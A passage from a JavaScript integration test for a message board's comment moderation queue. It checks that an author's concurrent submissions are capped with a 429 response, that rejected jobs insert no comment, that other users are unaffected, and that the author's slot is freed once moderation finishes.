  })).status, 200);
  const submit = (session, content) => session.request('board', '/api/posts/3/comments', {
    method: 'POST', body: { content },
  });
  const firstTwo = await Promise.all([
    submit(author, 'queue job one'), submit(author, 'queue job two'),
  ]);
  assert.ok(firstTwo.every(result => result.status === 201));
  const excess = await submit(author, 'queue job three');
  assert.equal(excess.status, 429);
  const visible = await author.request('board', '/api/posts/3');
  assert.equal(visible.data.post.comments.length, 2,
    'A rejected moderation job still inserted a comment');

  const other = new BrowserSession(server.boardBase, server.judgeBase);
  const otherSignup = await other.request('board', '/api/signup', {
    method: 'POST', body: { username: uniqueName('queueother'), password },
  });
  assert.equal((await other.request('board', '/api/activate', {
    method: 'POST', body: { activation: otherSignup.data.activation },
  })).status, 200);
  const independent = await submit(other, 'other author can still queue');
  assert.equal(independent.status, 201);

  let resumed;
  for (let attempt = 0; attempt < 100; attempt++) {
    resumed = await submit(author, 'queue slot released');
    if (resumed.status === 201) break;
    assert.equal(resumed.status, 429);
    await delay(100);
  }
  assert.equal(resumed?.status, 201, 'Completed moderation did not release the author slot');
});
